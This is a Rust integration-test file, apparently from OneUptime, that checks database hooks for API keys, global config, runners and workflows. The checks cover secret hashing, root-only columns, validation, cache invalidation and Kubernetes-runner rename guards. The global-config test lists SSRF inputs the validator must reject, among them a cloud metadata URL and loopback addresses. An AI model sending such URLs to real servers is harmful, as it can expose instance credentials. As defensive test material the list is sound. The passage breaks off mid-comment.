//! Comprehensive live PostgreSQL + Valkey integration tests for all core table hooks and
//! notification log hooks registered by `ou-model-hooks`:
//! `ApiKey`, `GlobalConfig`, `Runner`, `Workflow`, `RunbookExecution`, `RunnerJob`,
//! `MonitorProbe`, `UserTotpAuth`, `BackupSetting`, `DataAlert`, `MetricType`,
//! `TelemetryException`, `TelemetrySourceMap`, `WorkspaceNotificationLog`,
//! `CallLog`, `EmailLog`, `LlmLog`, `PushNotificationLog`, `SmsLog`, `TelegramLog`,
//! `WebhookLog`, `WhatsAppLog`, and `WorkspaceProjectAuthToken`.

use async_trait::async_trait;
use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use base64::Engine;
use chrono::Utc;
use ou_cache::{LocalCacheBackend, ValkeyCacheBackend};
use ou_crypto::legacy_hash_bare;
use ou_db_pg::{
    AccessChange, AccessChangeAnnouncer, AccessChangeRelay, DbError, DeleteBy, InteractionProps,
    PermissionScope, PgHookRegistry, PgRow, PgService, PgServiceConfig, SqlxPgExecutor, UpdateBy,
    UserPermission, UserTenantAccessPermission,
};
use ou_model_hooks::api_key::API_KEY_CACHE_GENERATION_NAMESPACE;
use ou_model_hooks::cache_generations::format_cache_key;
use ou_model_hooks::global_config::{
    NOTIFICATION_GLOBAL_CONFIG_GENERATION_KEY, NOTIFICATION_GLOBAL_CONFIG_GENERATION_NAMESPACE,
    TELEGRAM_WEBHOOK_SECRET_GENERATION_KEY, TELEGRAM_WEBHOOK_SECRET_GENERATION_NAMESPACE,
};
use ou_model_hooks::metric_type::METRIC_TYPE_CATALOG_GENERATION_NAMESPACE;
use ou_model_hooks::monitor_probe::PROBE_PENDING_WORK_KEY_PREFIX;
use ou_model_hooks::probe_pending_work::{self, feature as probe_feature, ProbePendingWork};
use ou_model_hooks::runbook_access::{
    check_may_start, reaches_runbook, RUNBOOK_ADVANCE_GRANULAR_PERMISSIONS,
    RUNBOOK_BLOCKED_IN_SET_UP_MESSAGE, RUNBOOK_RUN_GRANULAR_PERMISSIONS,
};
use ou_model_hooks::runbook_execution::RUN_STARTS_WITH_ITS_RUNBOOK_MESSAGE;
use ou_model_hooks::runner::BUNDLED_GLOBAL_RUNNER_ID;
use ou_model_hooks::telemetry_exception::GROUP_FINGERPRINTS_GENERATION_NAMESPACE;
use ou_model_hooks::telemetry_source_map::{inflate_source_map_brotli, TelemetrySourceMapHooks};
use ou_model_hooks::{register_model_hooks, HookCache, ModelHookDeps};
use ou_schema_ir::{find_pg_table, PgTableDescriptor};
use parking_lot::Mutex;
use serde_json::{json, Map, Value};
use sha2::{Digest, Sha256};
use sqlx::PgPool;
use std::collections::HashMap;
use std::sync::Arc;
use std::time::Duration;
use uuid::Uuid;

type TestResult = Result<(), Box<dyn std::error::Error>>;

#[derive(Default)]
struct RecordingAnnouncer(Mutex<Vec<AccessChange>>);

#[async_trait]
impl AccessChangeAnnouncer for RecordingAnnouncer {
    async fn announce(&self, change: AccessChange) {
        self.0.lock().push(change);
    }
}

struct TestHarness {
    service: PgService,
    cache: Arc<dyn HookCache>,
    announced: Arc<RecordingAnnouncer>,
    project_id: Uuid,
    user_id: Uuid,
    other_user_id: Uuid,
}

fn table(name: &str) -> Result<&'static PgTableDescriptor, String> {
    find_pg_table(name).ok_or_else(|| format!("missing table descriptor: {name}"))
}

fn row(v: Value) -> PgRow {
    v.as_object().cloned().unwrap_or_default()
}

fn sha256_hex(raw: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(raw.as_bytes());
    hex::encode(hasher.finalize())
}

async fn connect_cache() -> Result<Arc<dyn HookCache>, Box<dyn std::error::Error>> {
    if let Ok(url) = std::env::var("OU_TEST_VALKEY_URL") {
        let trimmed = url.trim();
        if !trimmed.is_empty() {
            let backend = ValkeyCacheBackend::connect(trimmed).await?;
            return Ok(Arc::new(backend));
        }
    }
    Ok(Arc::new(LocalCacheBackend::new(1024)))
}

async fn build_harness(pool: &PgPool) -> Result<TestHarness, Box<dyn std::error::Error>> {
    let project_id = Uuid::new_v4();
    let user_id = Uuid::new_v4();
    let other_user_id = Uuid::new_v4();

    sqlx::query(
        "INSERT INTO \"Project\" (_id, version, name, slug) VALUES ($1, 1, 'CoreHooksCo', $2)",
    )
    .bind(project_id)
    .bind(format!("proj-{}", project_id.simple()))
    .execute(pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"User\" (_id, version, name, email, slug) VALUES ($1, 1, 'Alice', $2, $3)",
    )
    .bind(user_id)
    .bind(format!("alice-{}@example.com", user_id.simple()))
    .bind(format!("alice-{}", user_id.simple()))
    .execute(pool)
    .await?;

    sqlx::query(
        "INSERT INTO \"User\" (_id, version, name, email, slug) VALUES ($1, 1, 'Bob', $2, $3)",
    )
    .bind(other_user_id)
    .bind(format!("bob-{}@example.com", other_user_id.simple()))
    .bind(format!("bob-{}", other_user_id.simple()))
    .execute(pool)
    .await?;

    // Make both users accepted project team members so project-reference checks pass.
    let team_id = Uuid::new_v4();
    sqlx::query(
        "INSERT INTO \"Team\" (_id, version, \"projectId\", name, slug) VALUES ($1, 1, $2, 'Core', $3)",
    )
    .bind(team_id)
    .bind(project_id)
    .bind(format!("core-{}", team_id.simple()))
    .execute(pool)
    .await?;
    for uid in [user_id, other_user_id] {
        sqlx::query(
            "INSERT INTO \"TeamMember\" (_id, version, \"projectId\", \"teamId\", \"userId\", \"hasAcceptedInvitation\") \
             VALUES ($1, 1, $2, $3, $4, true)",
        )
        .bind(Uuid::new_v4())
        .bind(project_id)
        .bind(team_id)
        .bind(uid)
        .execute(pool)
        .await?;
    }

    let cache = connect_cache().await?;
    let relay = AccessChangeRelay::new();
    let announced = Arc::new(RecordingAnnouncer::default());
    relay.relay_to(announced.clone());

    let deps = ModelHookDeps::new()
        .with_postgres(pool.clone())
        .with_cache(Arc::clone(&cache))
        .with_access_changes(relay);

    let mut hooks = PgHookRegistry::new();
    register_model_hooks(&mut hooks, &deps)?;

    let service = PgService::new(
        Arc::new(SqlxPgExecutor::new(pool.clone(), None)),
        PgServiceConfig {
            hooks,
            ..PgServiceConfig::default()
        },
    );

    Ok(TestHarness {
        service,
        cache,
        announced,
        project_id,
        user_id,
        other_user_id,
    })
}

fn user_props_with_perms(
    user_id: Uuid,
    project_id: Uuid,
    perms: Vec<UserPermission>,
) -> InteractionProps {
    let mut props = InteractionProps::for_user(user_id.to_string(), Some(project_id.to_string()));
    let mut tenants = HashMap::new();
    tenants.insert(
        project_id.to_string(),
        UserTenantAccessPermission {
            permissions: perms,
            is_sso_sign_in_awaited: false,
        },
    );
    props.user_tenant_access_permission = tenants;
    props
}

fn owner_props(h: &TestHarness) -> InteractionProps {
    user_props_with_perms(
        h.user_id,
        h.project_id,
        vec![UserPermission::allow("ProjectOwner")],
    )
}

fn member_props(h: &TestHarness, user_id: Uuid, extra_perms: &[&str]) -> InteractionProps {
    let mut perms = vec![UserPermission::allow("ProjectMember")];
    for p in extra_perms {
        perms.push(UserPermission::allow(*p));
    }
    user_props_with_perms(user_id, h.project_id, perms)
}

// ---------------------------------------------------------------------------
// 1. ApiKey
// ---------------------------------------------------------------------------

#[tokio::test]
async fn api_key_lifecycle_hashing_hiding_and_cache_invalidation() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("ApiKey")?;
    let owner = owner_props(&h);
    let root = InteractionProps::root();

    // Non-root create generates a random UUIDv4 key (36 chars), returns raw key ONCE,
    // persists keyed SHA-256 digest (`legacy_hash_bare`) in DB and last 4 chars in apiKeyHint.
    let created = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "CI Key",
                "expiresAt": "2030-01-01T00:00:00Z"
            })),
            &owner,
            vec![],
        )
        .await?;

    let key_id_str = created
        .record
        .get("_id")
        .and_then(Value::as_str)
        .ok_or("missing _id")?
        .to_string();
    let key_id = Uuid::parse_str(&key_id_str)?;
    let raw_key = created
        .record
        .get("apiKey")
        .and_then(Value::as_str)
        .ok_or("expected one-time raw apiKey on create response")?
        .to_string();
    assert_eq!(raw_key.len(), 36);
    assert!(Uuid::try_parse(&raw_key).is_ok());
    let expected_digest = ou_crypto::legacy_hash_bare(&raw_key, h.service.encryption_secret());
    let expected_hint = &raw_key[raw_key.len() - 4..];

    let (stored_digest, stored_hint): (String, Option<String>) =
        sqlx::query_as("SELECT \"apiKey\", \"apiKeyHint\" FROM \"ApiKey\" WHERE _id = $1")
            .bind(key_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(stored_digest, expected_digest);
    assert_eq!(stored_hint.as_deref(), Some(expected_hint));

    // Non-root find strips apiKey even when explicitly requested
    let found_non_root = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": key_id_str })),
            Some(&row(
                json!({ "_id": true, "name": true, "apiKey": true, "apiKeyHint": true }),
            )),
            None,
            0,
            1,
            &owner,
            false,
        )
        .await?;
    let non_root_row = found_non_root.rows.first().ok_or("missing key row")?;
    assert!(!non_root_row.contains_key("apiKey"));
    assert_eq!(
        non_root_row.get("apiKeyHint").and_then(Value::as_str),
        Some(expected_hint)
    );

    // Root find sees the stored digest
    let found_root = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": key_id_str })),
            Some(&row(json!({ "_id": true, "apiKey": true }))),
            None,
            0,
            1,
            &root,
            false,
        )
        .await?;
    assert_eq!(
        found_root
            .rows
            .first()
            .and_then(|r| r.get("apiKey"))
            .and_then(Value::as_str),
        Some(expected_digest.as_str())
    );

    // Non-root direct update to apiKey or apiKeyHint is refused with NotAuthorized
    let bad_upd = h
        .service
        .update_by(
            tbl,
            UpdateBy::by_id(key_id, row(json!({ "apiKeyHint": "abcd" })), owner.clone()),
        )
        .await;
    assert!(matches!(bad_upd, Err(DbError::NotAuthorized(_))));

    // Root create with pre-hashed key + valid hint preserves digest without overwriting response
    let pre_hash = sha256_hex("preset-raw-value-1234");
    let root_created = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "PreHashed Key",
                "expiresAt": "2030-01-01T00:00:00Z",
                "apiKey": pre_hash,
                "apiKeyHint": "1234"
            })),
            &root,
            vec![],
        )
        .await?;
    assert_eq!(
        root_created.record.get("apiKey").and_then(Value::as_str),
        Some(pre_hash.as_str())
    );

    // Seed Valkey cache entries and verify update + delete invalidate them
    let id_cache_key = format!("api-key:{key_id}");
    let hash_cache_key = format!("api-key:hash:{expected_digest}");
    h.cache
        .set(&id_cache_key, "cached".to_string(), Duration::from_secs(60))
        .await?;
    h.cache
        .set(
            &hash_cache_key,
            "cached".to_string(),
            Duration::from_secs(60),
        )
        .await?;

    let updated = h
        .service
        .update_by(
            tbl,
            UpdateBy::by_id(
                key_id,
                row(json!({ "name": "CI Key Renamed" })),
                owner.clone(),
            ),
        )
        .await?;
    assert_eq!(updated, 1);
    assert_eq!(h.cache.get(&id_cache_key).await?, None);
    assert_eq!(h.cache.get(&hash_cache_key).await?, None);
    let gen_key = format_cache_key(API_KEY_CACHE_GENERATION_NAMESPACE, "all");
    assert!(h.cache.get(&gen_key).await?.is_some());

    // Re-seed and verify delete also invalidates
    h.cache
        .set(
            &id_cache_key,
            "cached2".to_string(),
            Duration::from_secs(60),
        )
        .await?;
    let deleted = h
        .service
        .delete_by(tbl, DeleteBy::by_id(key_id, owner))
        .await?;
    assert_eq!(deleted, 1);
    assert_eq!(h.cache.get(&id_cache_key).await?, None);

    Ok(())
}

// ---------------------------------------------------------------------------
// 2. GlobalConfig
// ---------------------------------------------------------------------------

#[tokio::test]
async fn global_config_root_columns_validations_announcements_and_cache() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("GlobalConfig")?;
    let root = InteractionProps::root();
    let admin = InteractionProps::master_admin(Some(h.user_id.to_string()));

    // Clear any pre-seeded GlobalConfig row in the fresh DB so create tests run cleanly.
    sqlx::query("DELETE FROM \"GlobalConfig\"")
        .execute(&pool)
        .await?;

    // Non-root create attempting to write root-only columns is refused
    let bad_create = h
        .service
        .create(
            tbl,
            row(json!({ "masterApiKey": "secret", "brandingProductName": "Evil" })),
            &admin,
            vec![],
        )
        .await;
    assert!(matches!(bad_create, Err(DbError::NotAuthorized(_))));

    // Root creates GlobalConfig with root-only fields populated
    let created = h
        .service
        .create(
            tbl,
            row(json!({
                "masterApiKey": "root-master-key-hash",
                "masterApiKeyHint": "beef",
                "brandingProductName": "AcmeStatus",
                "helpAndSupport": { "email": "help@acme.com" },
                "selfMonitoring": { "enabled": true },
                "clickhouseDataPruningThresholdPercent": 90,
                "clickhouseDataPruningTargetPercent": 75,
                "maxTelemetryRetentionInDays": 90,
                "defaultTelemetryRetentionInDays": 60
            })),
            &root,
            vec![],
        )
        .await?;
    let gc_id = Uuid::parse_str(
        created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing GlobalConfig _id")?,
    )?;

    // Master admin find strips all root-only read columns
    let admin_rows = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": gc_id.to_string() })),
            Some(&row(json!({
                "_id": true,
                "masterApiKey": true,
                "masterApiKeyHint": true,
                "brandingProductName": true,
                "helpAndSupport": true,
                "selfMonitoring": true,
                "clickhouseDataPruningThresholdPercent": true
            }))),
            None,
            0,
            1,
            &admin,
            false,
        )
        .await?;
    let admin_row = admin_rows.rows.first().ok_or("missing admin row")?;
    assert!(!admin_row.contains_key("masterApiKey"));
    assert!(!admin_row.contains_key("masterApiKeyHint"));
    assert!(!admin_row.contains_key("brandingProductName"));
    assert!(!admin_row.contains_key("helpAndSupport"));
    assert!(!admin_row.contains_key("selfMonitoring"));
    assert_eq!(
        admin_row
            .get("clickhouseDataPruningThresholdPercent")
            .and_then(Value::as_i64),
        Some(90)
    );

    // Master admin cannot update root-only groups
    for col in [
        "enterpriseLicenseKey",
        "latestReleaseVersion",
        "lastMigratedVersion",
        "serverSendingHealth",
        "brandingLogo",
    ] {
        let err = h
            .service
            .update_by(
                tbl,
                UpdateBy::by_id(gc_id, row(json!({ col: "tamper" })), admin.clone()),
            )
            .await;
        assert!(
            matches!(err, Err(DbError::NotAuthorized(_))),
            "expected NotAuthorized for {col}"
        );
    }

    // Telegram secret validation
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "telegramWebhookSecretToken": "too-short" })),
                    admin.clone()
                )
            )
            .await,
        Err(DbError::BadData(_))
    ));
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "telegramWebhookSecretToken": "invalid$chars_012345678901234567890123" })),
                    admin.clone()
                )
            )
            .await,
        Err(DbError::BadData(_))
    ));

    // ClickHouse pruning percentage validation (target must be < threshold)
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "clickhouseDataPruningTargetPercent": 90 })),
                    admin.clone()
                )
            )
            .await,
        Err(DbError::BadData(_))
    ));
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "clickhouseDataPruningThresholdPercent": 105 })),
                    admin.clone()
                )
            )
            .await,
        Err(DbError::BadData(_))
    ));

    // Retention bounds: default > max rejected; lowering max clamps stored default
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "defaultTelemetryRetentionInDays": 120 })),
                    admin.clone()
                )
            )
            .await,
        Err(DbError::BadData(_))
    ));
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(
                gc_id,
                row(json!({ "maxTelemetryRetentionInDays": 30 })),
                admin.clone(),
            ),
        )
        .await?;
    let (clamped_default,): (Option<i32>,) = sqlx::query_as(
        "SELECT \"defaultTelemetryRetentionInDays\" FROM \"GlobalConfig\" WHERE _id = $1",
    )
    .bind(gc_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(clamped_default, Some(30));

    // Session length validation
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "sessionLengthInMinutes": 5 })),
                    admin.clone()
                )
            )
            .await,
        Err(DbError::BadData(_))
    ));

    // Gateway URL SSRF validation
    for bad_url in [
        "ftp://gateway.example.com/hook",
        "http://localhost:8080/hook",
        "http://127.0.0.1/hook",
        "http://169.254.169.254/latest/meta-data/",
        "https://user:pass@gateway.example.com/hook",
    ] {
        let err = h
            .service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    gc_id,
                    row(json!({ "callAndSmsGatewayUrl": bad_url })),
                    admin.clone(),
                ),
            )
            .await;
        assert!(
            matches!(err, Err(DbError::BadData(_))),
            "expected SSRF/URL rejection for {bad_url}"
        );
    }

    // Valid update touching gateway URL, telegram secret, sign-in rules, session lengths, and
    // master API key toggle -> announces all 3 AccessChange variants + bumps both Valkey gens!
    let valid_secret = "Valid_Telegram_Webhook_Secret_Token_123456";
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(
                gc_id,
                row(json!({
                    "callAndSmsGatewayUrl": "https://gateway.example.com/v1/send",
                    "telegramWebhookSecretToken": valid_secret,
                    "requireSsoForLogin": true,
                    "sessionLengthInMinutes": 120,
                    "isMasterApiKeyEnabled": true
                })),
                root.clone(),
            ),
        )
        .await?;

    let events = h.announced.0.lock().clone();
    assert!(events.contains(&AccessChange::MasterApiKeyChanged));
    assert!(events.contains(&AccessChange::SignInRulesChanged { project_id: None }));
    assert!(events.contains(&AccessChange::SessionLengthsChanged));

    let tg_key = format_cache_key(
        TELEGRAM_WEBHOOK_SECRET_GENERATION_NAMESPACE,
        TELEGRAM_WEBHOOK_SECRET_GENERATION_KEY,
    );
    let notif_key = format_cache_key(
        NOTIFICATION_GLOBAL_CONFIG_GENERATION_NAMESPACE,
        NOTIFICATION_GLOBAL_CONFIG_GENERATION_KEY,
    );
    assert!(h.cache.get(&tg_key).await?.is_some());
    assert!(h.cache.get(&notif_key).await?.is_some());

    Ok(())
}

// ---------------------------------------------------------------------------
// 3. Runner
// ---------------------------------------------------------------------------

/// A text as a request may send it: plain, or in the envelope of a typed value.
fn spellings_of(text: &str) -> [Value; 3] {
    [
        json!(text),
        json!({ "_type": "Name", "value": text }),
        json!({ "_type": "URL", "value": text }),
    ]
}

#[tokio::test]
async fn runner_invariants_default_clearing_cache_and_bundled_delete_guard() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("Runner")?;
    let root = InteractionProps::root();
    let owner = owner_props(&h);

    // Non-root cannot create kubernetes-agent/ runner, however the name is sent
    for name in spellings_of("kubernetes-agent/prod") {
        let bad_k8s = h
            .service
            .create(
                tbl,
                row(json!({ "projectId": h.project_id.to_string(), "name": name })),
                &owner,
                vec![],
            )
            .await;
        assert!(
            matches!(bad_k8s, Err(DbError::BadData(ref refusal)) if refusal.contains("reserved")),
            "{name}: {bad_k8s:?}"
        );
    }

    // Global runner cannot have projectId or canRunAiCommands=true
    let bad_global_proj = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "Bad Global",
                "isGlobalRunner": true
            })),
            &root,
            vec![],
        )
        .await;
    assert!(matches!(bad_global_proj, Err(DbError::BadData(_))));

    let bad_global_ai = h
        .service
        .create(
            tbl,
            row(json!({
                "name": "Bad Global AI",
                "isGlobalRunner": true,
                "canRunAiCommands": true
            })),
            &root,
            vec![],
        )
        .await;
    assert!(matches!(bad_global_ai, Err(DbError::BadData(_))));

    // Placeholder shipped key is rejected
    let bad_key = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "PlaceholderRunner",
                "key": "please-change-this-to-something-random"
            })),
            &owner,
            vec![],
        )
        .await;
    assert!(matches!(bad_key, Err(DbError::BadData(_))));

    // Create Runner 1 as project default -> defaults agentVersion/connectionStatus/key
    let r1 = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "Runner One",
                "isProjectDefault": true,
                "canRunRunbooks": true
            })),
            &owner,
            vec![],
        )
        .await?;
    let r1_id = Uuid::parse_str(
        r1.record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing r1 _id")?,
    )?;
    assert_eq!(
        r1.record.get("agentVersion").and_then(Value::as_str),
        Some("1.0.0")
    );
    assert_eq!(
        r1.record.get("connectionStatus").and_then(Value::as_str),
        Some("disconnected")
    );
    assert!(r1
        .record
        .get("key")
        .and_then(Value::as_str)
        .is_some_and(|k| !k.is_empty()));

    // Create Runner 2 as project default -> clears Runner 1's isProjectDefault!
    let r2 = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "Runner Two",
                "isProjectDefault": true,
                "canRunRunbooks": true
            })),
            &owner,
            vec![],
        )
        .await?;
    let r2_id = Uuid::parse_str(
        r2.record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing r2 _id")?,
    )?;

    let (r1_default,): (bool,) =
        sqlx::query_as("SELECT \"isProjectDefault\" FROM \"Runner\" WHERE _id = $1")
            .bind(r1_id)
            .fetch_one(&pool)
            .await?;
    assert!(!r1_default);

    // Mutating isGlobalRunner or projectId on update is forbidden
    assert!(matches!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(r2_id, row(json!({ "isGlobalRunner": true })), root.clone())
            )
            .await,
        Err(DbError::BadData(_))
    ));

    // Seed Valkey auth cache & idle marker, then change capability -> invalidates auth & bumps enq-seq!
    let auth_key = format!("runner:auth:{r1_id}");
    let idle_key = format!("runner:idle:runner:{r1_id}");
    let seq_key = format!("runner:enq-seq:runner:{r1_id}");
    h.cache
        .set(&auth_key, "ok".to_string(), Duration::from_secs(60))
        .await?;
    h.cache
        .set(&idle_key, "1".to_string(), Duration::from_secs(60))
        .await?;

    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(
                r1_id,
                row(json!({ "canRunRunbooks": false })),
                owner.clone(),
            ),
        )
        .await?;
    assert_eq!(h.cache.get(&auth_key).await?, None);
    assert_eq!(h.cache.get(&idle_key).await?, None);
    assert!(h.cache.get(&seq_key).await?.is_some());
    let _ = h.cache.delete(&seq_key).await;

    // Seed bundled global runner and verify non-root delete is refused
    let bundled_uuid = Uuid::parse_str(BUNDLED_GLOBAL_RUNNER_ID)?;
    h.service
        .create(
            tbl,
            row(json!({
                "_id": BUNDLED_GLOBAL_RUNNER_ID,
                "name": "OneUptime Global Runner",
                "isGlobalRunner": true
            })),
            &root,
            vec![],
        )
        .await?;
    let admin = InteractionProps::master_admin(Some(h.user_id.to_string()));
    let del_bundled = h
        .service
        .delete_by(tbl, DeleteBy::by_id(bundled_uuid, admin))
        .await;
    assert!(matches!(
        del_bundled,
        Err(DbError::BadData(msg)) if msg.contains("bundled global runner")
    ));

    // Deleting r2 invalidates runner:auth:<r2_id>
    let r2_auth = format!("runner:auth:{r2_id}");
    h.cache
        .set(&r2_auth, "ok".to_string(), Duration::from_secs(60))
        .await?;
    assert_eq!(
        h.service
            .delete_by(tbl, DeleteBy::by_id(r2_id, owner))
            .await?,
        1
    );
    assert_eq!(h.cache.get(&r2_auth).await?, None);

    Ok(())
}

/// Regression test for #21716: any rename of a Kubernetes agent runner (`kubernetes-agent/<cluster>`)
/// is refused (even within the `kubernetes-agent/` prefix or with extra whitespace), while posting
/// the unchanged name still succeeds; and a runner identified as in-cluster via `hostInfo.kubernetes`
/// cannot have `canRunRunbooks` or `isProjectDefault` enabled.
#[tokio::test]
async fn kubernetes_agent_runner_cannot_be_renamed_and_posture_guards_capabilities() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("Runner")?;
    let owner = owner_props(&h);
    let root = InteractionProps::root();

    // 1. In-cluster runner registered by the kubernetes-agent chart (root create).
    let k8s_runner = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "kubernetes-agent/auto-c1",
                "canRunRunbooks": false,
                "canRunAiCommands": true,
            })),
            &root,
            vec![],
        )
        .await?;
    let k8s_id = Uuid::parse_str(
        k8s_runner
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing k8s runner _id")?,
    )?;

    // Every rename is refused: within prefix, to another cluster, outside prefix, or padded.
    for new_name in [
        "kubernetes-agent/auto-c1 (Europe)",
        "kubernetes-agent/other",
        "plain-runner",
        " kubernetes-agent/auto-c1 ",
    ]
    .into_iter()
    .flat_map(spellings_of)
    {
        let renamed = h
            .service
            .update_by(
                tbl,
                UpdateBy::by_id(k8s_id, row(json!({ "name": new_name })), owner.clone()),
            )
            .await;
        assert!(
            matches!(renamed, Err(DbError::BadData(ref msg)) if msg.contains("cannot be renamed")),
            "expected rename refusal for {new_name:?}, got: {renamed:?}"
        );
    }

    // And no other runner takes such a name.
    let plain = h
        .service
        .create(
            tbl,
            row(json!({ "projectId": h.project_id.to_string(), "name": "plain" })),
            &owner,
            vec![],
        )
        .await?;
    let plain_id = Uuid::parse_str(plain.record["_id"].as_str().ok_or("no plain runner")?)?;
    for name in spellings_of("kubernetes-agent/prod") {
        let renamed = h
            .service
            .update_by(
                tbl,
                UpdateBy::by_id(plain_id, row(json!({ "name": name })), owner.clone()),
            )
            .await;
        assert!(
            matches!(renamed, Err(DbError::BadData(ref msg)) if msg.contains("reserved")),
            "{name}: {renamed:?}"
        );
    }

    // Re-posting the exact stored name while updating description still saves.
    assert_eq!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    k8s_id,
                    row(json!({
                        "name": "kubernetes-agent/auto-c1",
                        "description": "Europe cluster"
                    })),
                    owner.clone(),
                ),
            )
            .await?,
        1
    );

    // 2. Runner with plain name but in-cluster `hostInfo.kubernetes` posture.
    let posture_runner = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "cluster-agent-plain",
                "canRunRunbooks": false,
                "canRunAiCommands": true,
                "hostInfo": {
                    "kubernetes": {
                        "inCluster": true,
                        "clusterIdentifier": "cc"
                    }
                }
            })),
            &root,
            vec![],
        )
        .await?;
    let posture_id = Uuid::parse_str(
        posture_runner
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing posture runner _id")?,
    )?;

    let enable_runbooks = h
        .service
        .update_by(
            tbl,
            UpdateBy::by_id(
                posture_id,
                row(json!({ "canRunRunbooks": true })),
                owner.clone(),
            ),
        )
        .await;
    assert!(
        matches!(enable_runbooks, Err(DbError::BadData(ref msg)) if msg.contains("canRunRunbooks")),
        "expected canRunRunbooks refusal for in-cluster posture runner, got: {enable_runbooks:?}"
    );

    let set_default = h
        .service
        .update_by(
            tbl,
            UpdateBy::by_id(
                posture_id,
                row(json!({ "isProjectDefault": true })),
                owner.clone(),
            ),
        )
        .await;
    assert!(
        matches!(set_default, Err(DbError::BadData(ref msg)) if msg.contains("project default")),
        "expected isProjectDefault refusal for in-cluster posture runner, got: {set_default:?}"
    );

    // Updating description on a posture-identified runner still succeeds.
    assert_eq!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    posture_id,
                    row(json!({ "description": "In-cluster kubectl runner" })),
                    owner,
                ),
            )
            .await?,
        1
    );

    Ok(())
}

// ---------------------------------------------------------------------------
// 4. Workflow
// ---------------------------------------------------------------------------

#[tokio::test]
async fn workflow_signing_secret_run_as_trigger_denorm_and_graph_revision() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("Workflow")?;
    let owner = owner_props(&h);

    // Invalid webhookSigningSecret (no whsec_ prefix, bad base64, too short) rejected
    for bad in ["not-prefixed", "whsec_not*valid*b64", "whsec_c2hvcnQ="] {
        let err = h
            .service
            .create(
                tbl,
                row(json!({
                    "projectId": h.project_id.to_string(),
                    "name": "Bad WF",
                    "webhookSigningSecret": bad
                })),
                &owner,
                vec![],
            )
            .await;
        assert!(
            matches!(err, Err(DbError::BadData(_))),
            "expected BadData for secret {bad}"
        );
    }

    // Valid whsec_ secret (24 bytes base64) + graph with trigger + runAs=ProjectOwner
    let valid_secret = format!("whsec_{}", BASE64_STANDARD.encode([0x5au8; 24]));
    let graph_v1 = json!({
        "nodes": [
            {
                "id": "n1",
                "data": {
                    "componentType": "Trigger",
                    "nodeType": "Node",
                    "metadataId": "webhook",
                    "arguments": { "path": "/hook" }
                }
            }
        ],
        "edges": []
    });

    let created = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "Incident Alert Flow",
                "webhookSigningSecret": valid_secret,
                "runAs": "ProjectOwner",
                "graph": graph_v1
            })),
            &owner,
            vec![],
        )
        .await?;

    let wf_id = Uuid::parse_str(
        created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing wf _id")?,
    )?;

    let (is_set, rev, trigger_id, hash_present, given_by): (
        bool,
        i32,
        Option<String>,
        Option<String>,
        Option<Uuid>,
    ) = sqlx::query_as(
        "SELECT \"isWebhookSigningSecretSet\", \"graphRevision\", \"triggerId\", \
         \"webhookSecretKeyHash\", \"runAsGivenByUserId\" FROM \"Workflow\" WHERE _id = $1",
    )
    .bind(wf_id)
    .fetch_one(&pool)
    .await?;
    assert!(is_set);
    assert_eq!(rev, 0);
    assert_eq!(trigger_id.as_deref(), Some("webhook"));
    assert!(hash_present.is_some_and(|h| h.len() == 64));
    assert_eq!(given_by, Some(h.user_id));

    // OneUptime never gives the secret back, so an empty one, or null, sent with the rest of the
